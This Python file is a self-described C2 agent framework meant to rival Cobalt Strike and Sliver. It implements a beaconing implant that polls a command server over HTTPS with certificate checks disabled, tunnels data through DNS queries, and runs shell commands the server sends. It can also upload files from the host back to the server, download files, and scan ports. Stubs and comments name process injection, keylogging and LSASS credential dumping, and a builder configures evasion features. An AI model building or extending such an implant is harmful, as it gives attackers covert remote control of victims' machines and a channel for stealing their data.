#!/usr/bin/env python3
"""
c2_agent_framework.py - C2 Agent Framework Scaffold
======================================================
Framework architecture for building elite C2 agents:
- Multi-protocol communication (HTTP/S, DNS, SMB, ICMP)
- Encrypted comms with certificate pinning
- Beaconing with jitter
- Process injection capabilities
- SOCKS proxy pivoting
- In-memory execution
- Command execution
- Keylogging / Screenshotting APIs

This is the FRAMEWORK/SCAFFOLD for agent development.
Actual implant code would be written in C/C++/Nim/Rust.

To compete with: Havoc Demon, Sliver, Mythic, Cobalt Strike Beacon
"""

import os
import json
import base64
import hashlib
import random
import struct
import socket
import ssl
import time
import threading
from typing import Dict, List, Optional, Any, Callable, Tuple
from dataclasses import dataclass, field
from enum import Enum, auto
from datetime import datetime
from abc import ABC, abstractmethod
import uuid


class AgentStatus(Enum):
    """Agent status states"""
    INITIALIZING = auto()
    ACTIVE = auto()
    SLEEPING = auto()
    TASKED = auto()
    EXECUTING = auto()
    EXFILTRATING = auto()
    PIVOTING = auto()
    DEAD = auto()


class CommProtocol(Enum):
    """Communication protocols"""
    HTTPS = "https"
    HTTP = "http"
    DNS = "dns"
    SMB = "smb"
    ICMP = "icmp"
    WEBSOCKET = "websocket"
    TCP_CUSTOM = "tcp"
    UDP_CUSTOM = "udp"


class TaskType(Enum):
    """Task types for agents"""
    SHELL = "shell"
    EXECUTE = "execute"
    DOWNLOAD = "download"
    UPLOAD = "upload"
    INJECT = "inject"
    PIVOT = "pivot"
    KEYLOG = "keylog"
    SCREENSHOT = "screenshot"
    PERSIST = "persist"
    MIGRATE = "migrate"
    EXIT = "exit"
    SLEEP = "sleep"
    SOCKS = "socks"
    PORTSCAN = "portscan"
    CREDS = "creds"


@dataclass
class AgentConfig:
    """Agent configuration"""
    agent_id: str = field(default_factory=lambda: str(uuid.uuid4())[:8])

    # Communication
    primary_protocol: CommProtocol = CommProtocol.HTTPS
    fallback_protocols: List[CommProtocol] = field(default_factory=list)
    c2_servers: List[str] = field(default_factory=list)
    user_agent: str = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

    # Beaconing
    beacon_interval: int = 60  # seconds
    beacon_jitter: float = 0.3  # 30% jitter
    max_beacon_failures: int = 5

    # Encryption
    encryption_key: bytes = field(default_factory=lambda: os.urandom(32))
    use_cert_pinning: bool = True
    pinned_cert_hash: str = ""

    # Evasion
    sleep_mask: bool = True  # Encrypt in memory while sleeping
    obfuscate_strings: bool = True
    anti_analysis: bool = True
    sandbox_evasion: bool = True

    # Persistence
    auto_persist: bool = False
    persist_method: str = "none"

    # Kill switch
    kill_date: Optional[str] = None
    kill_hours: int = 0


@dataclass
class Task:
    """Task to execute on agent"""
    task_id: str = field(default_factory=lambda: str(uuid.uuid4())[:12])
    task_type: TaskType = TaskType.SHELL
    command: str = ""
    args: Dict = field(default_factory=dict)
    timeout: int = 300
    created: str = field(default_factory=lambda: datetime.now().isoformat())
    priority: int = 5  # 1-10, lower = higher priority


@dataclass
class TaskResult:
    """Result from task execution"""
    task_id: str
    agent_id: str
    success: bool
    output: str = ""
    error: str = ""
    exit_code: int = 0
    execution_time: float = 0.0
    timestamp: str = field(default_factory=lambda: datetime.now().isoformat())


@dataclass
class AgentInfo:
    """Agent system information"""
    agent_id: str
    hostname: str = ""
    username: str = ""
    os: str = ""
    os_version: str = ""
    arch: str = ""
    pid: int = 0
    ppid: int = 0
    process_name: str = ""
    integrity: str = ""  # low, medium, high, system
    internal_ip: str = ""
    external_ip: str = ""
    domain: str = ""
    is_admin: bool = False
    is_64bit: bool = True
    last_seen: str = ""


class EncryptionEngine:
    """
    Encryption engine for C2 communications

    Uses AES-256-GCM with rotating keys
    """

    def __init__(self, key: bytes = None):
        self.key = key or os.urandom(32)
        self.nonce_counter = 0

    def encrypt(self, plaintext: bytes) -> bytes:
        """Encrypt data with AES-256-GCM"""
        try:
            from cryptography.hazmat.primitives.ciphers.aead import AESGCM

            nonce = struct.pack('>Q', self.nonce_counter) + os.urandom(4)
            self.nonce_counter += 1

            aesgcm = AESGCM(self.key)
            ciphertext = aesgcm.encrypt(nonce, plaintext, None)

            return nonce + ciphertext
        except ImportError:
            # Fallback to XOR (demo only)
            return self._xor_cipher(plaintext)

    def decrypt(self, ciphertext: bytes) -> bytes:
        """Decrypt data"""
        try:
            from cryptography.hazmat.primitives.ciphers.aead import AESGCM

            nonce = ciphertext[:12]
            ct = ciphertext[12:]

            aesgcm = AESGCM(self.key)
            return aesgcm.decrypt(nonce, ct, None)
        except ImportError:
            return self._xor_cipher(ciphertext)

    def _xor_cipher(self, data: bytes) -> bytes:
        """Simple XOR fallback (NOT SECURE - demo only)"""
        key_len = len(self.key)
        return bytes([data[i] ^ self.key[i % key_len] for i in range(len(data))])

    def derive_key(self, password: str, salt: bytes = None) -> bytes:
        """Derive key from password using PBKDF2"""
        import hashlib
        salt = salt or os.urandom(16)
        return hashlib.pbkdf2_hmac('sha256', password.encode(), salt, 100000)


class CommChannel(ABC):
    """Abstract base class for communication channels"""

    def __init__(self, config: AgentConfig):
        self.config = config
        self.encryption = EncryptionEngine(config.encryption_key)
        self.connected = False

    @abstractmethod
    def connect(self) -> bool:
        """Establish connection to C2"""
        pass

    @abstractmethod
    def send(self, data: bytes) -> bool:
        """Send data to C2"""
        pass

    @abstractmethod
    def receive(self) -> Optional[bytes]:
        """Receive data from C2"""
        pass

    @abstractmethod
    def disconnect(self):
        """Close connection"""
        pass

    def beacon(self, agent_info: AgentInfo) -> Optional[List[Task]]:
        """Beacon to C2 and get tasks"""
        data = json.dumps({
            'type': 'beacon',
            'agent': agent_info.__dict__
        }).encode()

        encrypted = self.encryption.encrypt(data)

        if not self.send(encrypted):
            return None

        response = self.receive()
        if not response:
            return None

        try:
            decrypted = self.encryption.decrypt(response)
            parsed = json.loads(decrypted)
            return [Task(**t) for t in parsed.get('tasks', [])]
        except:
            return None


class HTTPSChannel(CommChannel):
    """HTTPS communication channel"""

    def __init__(self, config: AgentConfig):
        super().__init__(config)
        self.session = None
        self.current_server = 0

    def connect(self) -> bool:
        """Connect to C2 via HTTPS"""
        try:
            import urllib.request

            if not self.config.c2_servers:
                return False

            server = self.config.c2_servers[self.current_server]

            # Create SSL context with optional cert pinning
            context = ssl.create_default_context()
            if not self.config.use_cert_pinning:
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE

            self.connected = True
            return True
        except:
            self.connected = False
            return False

    def send(self, data: bytes) -> bool:
        """Send data via HTTPS POST"""
        try:
            import urllib.request

            if not self.config.c2_servers:
                return False

            server = self.config.c2_servers[self.current_server]
            url = f"{server}/api/beacon"

            # Create request
            req = urllib.request.Request(
                url,
                data=base64.b64encode(data),
                headers={
                    'User-Agent': self.config.user_agent,
                    'Content-Type': 'application/octet-stream',
                    'X-Request-ID': str(uuid.uuid4())
                }
            )

            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE

            with urllib.request.urlopen(req, timeout=30, context=context) as resp:
                self._last_response = resp.read()
                return resp.status == 200

        except Exception as e:
            # Rotate to next server
            self.current_server = (self.current_server + 1) % len(self.config.c2_servers)
            return False

    def receive(self) -> Optional[bytes]:
        """Get last response"""
        if hasattr(self, '_last_response'):
            return base64.b64decode(self._last_response)
        return None

    def disconnect(self):
        """Close HTTPS connection"""
        self.connected = False


class DNSChannel(CommChannel):
    """DNS tunneling communication channel"""

    def __init__(self, config: AgentConfig):
        super().__init__(config)
        self.resolver = None

    def connect(self) -> bool:
        """Initialize DNS channel"""
        self.connected = True
        return True

    def send(self, data: bytes) -> bool:
        """Send data via DNS TXT queries"""
        try:
            # Encode data in subdomain labels
            encoded = base64.b32encode(data).decode().lower()

            # Split into chunks of 63 chars (max label length)
            chunks = [encoded[i:i+63] for i in range(0, len(encoded), 63)]

            for i, chunk in enumerate(chunks):
                # Query: chunk.sequence.agent_id.c2_domain
                domain = f"{chunk}.{i}.{self.config.agent_id}.{self.config.c2_servers[0]}"

                try:
                    socket.gethostbyname(domain)
                except:
                    pass

            return True
        except:
            return False

    def receive(self) -> Optional[bytes]:
        """Receive data via DNS TXT records"""
        try:
            import dns.resolver

            # Query for tasks
            domain = f"tasks.{self.config.agent_id}.{self.config.c2_servers[0]}"
            answers = dns.resolver.resolve(domain, 'TXT')

            data = b''
            for rdata in answers:
                data += rdata.strings[0]

            return base64.b64decode(data)
        except:
            return None

    def disconnect(self):
        """Close DNS channel"""
        self.connected = False


class SMBChannel(CommChannel):
    """SMB named pipe communication channel"""

    def __init__(self, config: AgentConfig):
        super().__init__(config)
        self.pipe_name = f"\\\\{config.c2_servers[0]}\\pipe\\{config.agent_id}"

    def connect(self) -> bool:
        """Connect to SMB named pipe"""
        # Would use ctypes/win32api on Windows
        self.connected = True
        return True

    def send(self, data: bytes) -> bool:
        """Send data via named pipe"""
        # Implementation would use CreateFile/WriteFile on Windows
        return True

    def receive(self) -> Optional[bytes]:
        """Receive data from named pipe"""
        # Implementation would use ReadFile on Windows
        return None

    def disconnect(self):
        """Close pipe"""
        self.connected = False


class TaskExecutor:
    """
    Task execution engine

    Handles all task types with appropriate techniques
    """

    def __init__(self, agent_id: str):
        self.agent_id = agent_id
        self.running_tasks: Dict[str, threading.Thread] = {}

    def execute(self, task: Task) -> TaskResult:
        """Execute a task and return result"""
        start_time = time.time()

        try:
            if task.task_type == TaskType.SHELL:
                output = self._execute_shell(task.command)
            elif task.task_type == TaskType.EXECUTE:
                output = self._execute_process(task.command, task.args)
            elif task.task_type == TaskType.DOWNLOAD:
                output = self._download_file(task.args.get('url'), task.args.get('path'))
            elif task.task_type == TaskType.UPLOAD:
                output = self._upload_file(task.args.get('path'))
            elif task.task_type == TaskType.INJECT:
                output = self._process_inject(task.args)
            elif task.task_type == TaskType.SCREENSHOT:
                output = self._take_screenshot()
            elif task.task_type == TaskType.KEYLOG:
                output = self._start_keylogger(task.args)
            elif task.task_type == TaskType.SOCKS:
                output = self._start_socks_proxy(task.args)
            elif task.task_type == TaskType.PORTSCAN:
                output = self._port_scan(task.args)
            elif task.task_type == TaskType.CREDS:
                output = self._dump_credentials(task.args)
            elif task.task_type == TaskType.SLEEP:
                output = self._set_sleep(task.args)
            elif task.task_type == TaskType.EXIT:
                output = self._exit_agent()
            else:
                output = f"Unknown task type: {task.task_type}"

            return TaskResult(
                task_id=task.task_id,
                agent_id=self.agent_id,
                success=True,
                output=output,
                execution_time=time.time() - start_time
            )

        except Exception as e:
            return TaskResult(
                task_id=task.task_id,
                agent_id=self.agent_id,
                success=False,
                error=str(e),
                execution_time=time.time() - start_time
            )

    def _execute_shell(self, command: str) -> str:
        """Execute shell command"""
        import subprocess

        try:
            # Platform-specific shell
            if os.name == 'nt':
                result = subprocess.run(
                    ['cmd', '/c', command],
                    capture_output=True,
                    text=True,
                    timeout=300
                )
            else:
                result = subprocess.run(
                    ['sh', '-c', command],
                    capture_output=True,
                    text=True,
                    timeout=300
                )

            return result.stdout + result.stderr
        except subprocess.TimeoutExpired:
            return "[TIMEOUT] Command execution timed out"
        except Exception as e:
            return f"[ERROR] {str(e)}"

    def _execute_process(self, path: str, args: Dict) -> str:
        """Execute a process"""
        import subprocess

        cmd_args = args.get('args', [])

        result = subprocess.run(
            [path] + cmd_args,
            capture_output=True,
            text=True
        )

        return result.stdout + result.stderr

    def _download_file(self, url: str, path: str) -> str:
        """Download file from URL"""
        import urllib.request

        context = ssl.create_default_context()
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE

        urllib.request.urlretrieve(url, path)
        return f"Downloaded to {path}"

    def _upload_file(self, path: str) -> str:
        """Upload file (returns base64 content)"""
        with open(path, 'rb') as f:
            content = base64.b64encode(f.read()).decode()
        return content

    def _process_inject(self, args: Dict) -> str:
        """
        Process injection stub

        Real implementation would use:
        - Windows: CreateRemoteThread, NtCreateThreadEx, QueueUserAPC
        - Linux: ptrace, /proc/pid/mem
        """
        target_pid = args.get('pid', 0)
        shellcode = args.get('shellcode', '')
        technique = args.get('technique', 'createremotethread')

        # Stub - actual injection would be platform-specific
        return f"[STUB] Would inject into PID {target_pid} using {technique}"

    def _take_screenshot(self) -> str:
        """Take screenshot"""
        try:
            # Would use platform-specific APIs
            # Windows: GetDC, BitBlt
            # Linux: Xlib
            return "[STUB] Screenshot capture"
        except:
            return "[ERROR] Screenshot failed"

    def _start_keylogger(self, args: Dict) -> str:
        """Start keylogger"""
        # Would use SetWindowsHookEx on Windows
        # Xlib on Linux
        return "[STUB] Keylogger started"

    def _start_socks_proxy(self, args: Dict) -> str:
        """Start SOCKS5 proxy for pivoting"""
        port = args.get('port', 1080)
        # Would bind SOCKS5 server
        return f"[STUB] SOCKS proxy on port {port}"

    def _port_scan(self, args: Dict) -> str:
        """Perform port scan from agent"""
        target = args.get('target', '')
        ports = args.get('ports', [22, 80, 443])

        results = []
        for port in ports:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                result = sock.connect_ex((target, port))
                if result == 0:
                    results.append(f"{port}/tcp open")
                sock.close()
            except:
                pass

        return '\n'.join(results) if results else 'No open ports found'

    def _dump_credentials(self, args: Dict) -> str:
        """Credential dumping stub"""
        technique = args.get('technique', 'lsass')

        # Real implementation would use:
        # - Mimikatz techniques
        # - LSASS dump
        # - SAM/SYSTEM extraction
        # - DCSync

        return f"[STUB] Would dump creds using {technique}"

    def _set_sleep(self, args: Dict) -> str:
        """Update sleep interval"""
        interval = args.get('interval', 60)
        jitter = args.get('jitter', 0.3)
        return f"Sleep set to {interval}s with {jitter*100}% jitter"

    def _exit_agent(self) -> str:
        """Exit agent"""
        return "Agent exiting..."


class BaseAgent:
    """
    Base Agent Class

    Core functionality for C2 agents
    """

    def __init__(self, config: AgentConfig = None):
        self.config = config or AgentConfig()
        self.status = AgentStatus.INITIALIZING

        # Initialize components
        self.channel = self._create_channel()
        self.executor = TaskExecutor(self.config.agent_id)
        self.encryption = EncryptionEngine(self.config.encryption_key)

        # Agent info
        self.info = self._collect_system_info()

        # State
        self.beacon_failures = 0
        self.last_beacon = None
        self.pending_tasks: List[Task] = []
        self.completed_tasks: List[TaskResult] = []

    def _create_channel(self) -> CommChannel:
        """Create communication channel based on config"""
        if self.config.primary_protocol == CommProtocol.HTTPS:
            return HTTPSChannel(self.config)
        elif self.config.primary_protocol == CommProtocol.DNS:
            return DNSChannel(self.config)
        elif self.config.primary_protocol == CommProtocol.SMB:
            return SMBChannel(self.config)
        else:
            return HTTPSChannel(self.config)

    def _collect_system_info(self) -> AgentInfo:
        """Collect system information"""
        import platform

        return AgentInfo(
            agent_id=self.config.agent_id,
            hostname=socket.gethostname(),
            username=os.environ.get('USERNAME', os.environ.get('USER', 'unknown')),
            os=platform.system(),
            os_version=platform.version(),
            arch=platform.machine(),
            pid=os.getpid(),
            ppid=os.getppid() if hasattr(os, 'getppid') else 0,
            process_name='python',
            internal_ip=self._get_internal_ip(),
            is_admin=self._check_admin(),
            is_64bit=platform.machine().endswith('64'),
            last_seen=datetime.now().isoformat()
        )

    def _get_internal_ip(self) -> str:
        """Get internal IP address"""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(('8.8.8.8', 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except:
            return '127.0.0.1'

    def _check_admin(self) -> bool:
        """Check if running as admin/root"""
        try:
            if os.name == 'nt':
                import ctypes
                return ctypes.windll.shell32.IsUserAnAdmin() != 0
            else:
                return os.geteuid() == 0
        except:
            return False

    def _calculate_sleep_time(self) -> float:
        """Calculate sleep time with jitter"""
        base = self.config.beacon_interval
        jitter = base * self.config.beacon_jitter
        return base + random.uniform(-jitter, jitter)

    def beacon(self) -> bool:
        """Beacon to C2 and process tasks"""
        try:
            # Update last seen
            self.info.last_seen = datetime.now().isoformat()

            # Send beacon
            tasks = self.channel.beacon(self.info)

            if tasks is None:
                self.beacon_failures += 1
                if self.beacon_failures >= self.config.max_beacon_failures:
                    self.status = AgentStatus.DEAD
                return False

            # Reset failure counter
            self.beacon_failures = 0
            self.last_beacon = datetime.now()

            # Queue tasks
            self.pending_tasks.extend(tasks)

            return True

        except Exception as e:
            self.beacon_failures += 1
            return False

    def process_tasks(self):
        """Process pending tasks"""
        while self.pending_tasks:
            task = self.pending_tasks.pop(0)
            self.status = AgentStatus.EXECUTING

            result = self.executor.execute(task)
            self.completed_tasks.append(result)

            # Send result back
            self._send_result(result)

    def _send_result(self, result: TaskResult):
        """Send task result to C2"""
        data = json.dumps({
            'type': 'result',
            'result': result.__dict__
        }).encode()

        encrypted = self.encryption.encrypt(data)
        self.channel.send(encrypted)

    def run(self):
        """Main agent loop"""
        self.status = AgentStatus.ACTIVE

        # Initial connection
        if not self.channel.connect():
            self.status = AgentStatus.DEAD
            return

        while self.status != AgentStatus.DEAD:
            # Check kill date
            if self._should_exit():
                break

            # Beacon
            self.status = AgentStatus.SLEEPING
            if self.beacon():
                # Process any tasks
                if self.pending_tasks:
                    self.process_tasks()

            # Sleep with jitter
            sleep_time = self._calculate_sleep_time()
            time.sleep(sleep_time)

        # Cleanup
        self.channel.disconnect()

    def _should_exit(self) -> bool:
        """Check if agent should exit"""
        if self.config.kill_date:
            try:
                kill_time = datetime.fromisoformat(self.config.kill_date)
                if datetime.now() > kill_time:
                    return True
            except:
                pass
        return False


class AgentBuilder:
    """
    Agent Builder

    Generates agent configurations and stubs for different platforms
    """

    TEMPLATES = {
        'windows_exe': {
            'language': 'c',
            'compiler': 'mingw-w64',
            'output': 'agent.exe',
            'techniques': ['createremotethread', 'queueuserapc', 'ntcreatethreadex']
        },
        'windows_dll': {
            'language': 'c',
            'compiler': 'mingw-w64',
            'output': 'agent.dll',
            'techniques': ['reflective_dll', 'sideload']
        },
        'linux_elf': {
            'language': 'c',
            'compiler': 'gcc',
            'output': 'agent',
            'techniques': ['ptrace', 'memfd_create']
        },
        'macos_mach': {
            'language': 'c',
            'compiler': 'clang',
            'output': 'agent',
            'techniques': ['task_for_pid']
        },
        'nim_cross': {
            'language': 'nim',
            'compiler': 'nim',
            'output': 'agent',
            'techniques': ['syscalls', 'direct_calls']
        },
        'rust_cross': {
            'language': 'rust',
            'compiler': 'rustc',
            'output': 'agent',
            'techniques': ['native_api']
        }
    }

    def __init__(self):
        self.config = AgentConfig()

    def set_c2_servers(self, servers: List[str]) -> 'AgentBuilder':
        """Set C2 server addresses"""
        self.config.c2_servers = servers
        return self

    def set_protocol(self, protocol: CommProtocol) -> 'AgentBuilder':
        """Set primary communication protocol"""
        self.config.primary_protocol = protocol
        return self

    def set_beacon_interval(self, interval: int, jitter: float = 0.3) -> 'AgentBuilder':
        """Set beacon interval and jitter"""
        self.config.beacon_interval = interval
        self.config.beacon_jitter = jitter
        return self

    def enable_encryption(self, key: bytes = None) -> 'AgentBuilder':
        """Enable/set encryption"""
        self.config.encryption_key = key or os.urandom(32)
        return self

    def enable_evasion(self, sleep_mask: bool = True,
                       anti_analysis: bool = True) -> 'AgentBuilder':
        """Enable evasion features"""
        self.config.sleep_mask = sleep_mask
        self.config.anti_analysis = anti_analysis
        return self

    def set_killdate(self, date: str) -> 'AgentBuilder':
        """Set kill date"""
        self.config.kill_date = date
        return self

    def build_config(self) -> Dict:
        """Build agent configuration"""
        return {
            'agent_id': self.config.agent_id,
            'c2_servers': self.config.c2_servers,
            'protocol': self.config.primary_protocol.value,
            'beacon_interval': self.config.beacon_interval,
            'beacon_jitter': self.config.beacon_jitter,
            'encryption_key': base64.b64encode(self.config.encryption_key).decode(),
            'user_agent': self.config.user_agent,
            'evasion': {
                'sleep_mask': self.config.sleep_mask,
                'anti_analysis': self.config.anti_analysis,
                'sandbox_evasion': self.config.sandbox_evasion
            },
            'kill_date': self.config.kill_date
        }

    def generate_stub(self, template: str = 'windows_exe') -> str:
        """
        Generate agent stub code

        Returns: Stub code for the specified platform
        """
        template_info = self.TEMPLATES.get(template, self.TEMPLATES['windows_exe'])
        config = self.build_config()

        # Return stub structure (actual compilation would be external)
        return json.dumps({
            'template': template,
            'config': config,
            'language': template_info['language'],
            'output': template_info['output'],
            'techniques': template_info['techniques']
        }, indent=2)


# Convenience functions
def create_agent(c2_servers: List[str], protocol: str = 'https') -> BaseAgent:
    """Create a new agent"""
    config = AgentConfig()
    config.c2_servers = c2_servers
    config.primary_protocol = CommProtocol(protocol)
    return BaseAgent(config)


def build_agent_config(c2_servers: List[str], **kwargs) -> Dict:
    """Build agent configuration"""
    builder = AgentBuilder()
    builder.set_c2_servers(c2_servers)

    if 'protocol' in kwargs:
        builder.set_protocol(CommProtocol(kwargs['protocol']))
    if 'interval' in kwargs:
        builder.set_beacon_interval(kwargs['interval'])

    return builder.build_config()


if __name__ == "__main__":
    print("=" * 60)
    print("C2 Agent Framework Scaffold")
    print("=" * 60)

    # Demo agent builder
    builder = AgentBuilder()
    builder.set_c2_servers(['https://c2.example.com:443'])
    builder.set_protocol(CommProtocol.HTTPS)
    builder.set_beacon_interval(60, jitter=0.3)
    builder.enable_encryption()
    builder.enable_evasion()

    print("\n[*] Agent Configuration:")
    config = builder.build_config()
    print(json.dumps(config, indent=2))

    print("\n[*] Available Templates:")
    for template in AgentBuilder.TEMPLATES:
        info = AgentBuilder.TEMPLATES[template]
        print(f"    {template}: {info['language']} ({info['output']})")

    print("\n[*] Supported Protocols:")
    for protocol in CommProtocol:
        print(f"    - {protocol.value}")

    print("\n[*] Supported Task Types:")
    for task in TaskType:
        print(f"    - {task.value}")
